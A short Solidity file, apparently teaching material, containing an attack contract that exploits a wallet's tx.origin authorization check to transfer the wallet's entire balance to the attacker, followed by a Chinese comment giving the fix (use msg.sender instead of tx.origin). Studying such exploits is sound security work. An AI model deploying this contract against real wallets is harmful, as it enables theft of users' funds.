// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "./Vulnerable.sol";

contract Attack {
    address payable public owner;
    Wallet wallet;

    constructor(Wallet _wallet){
        wallet = Wallet(_wallet);
        owner = payable(msg.sender);
    }

    function attack() public {
        wallet.transfer(owner, address(wallet).balance);
    }
}

// 预防措施
// 在权限验证的时候，使用 msg.sender 代替 tx.origin
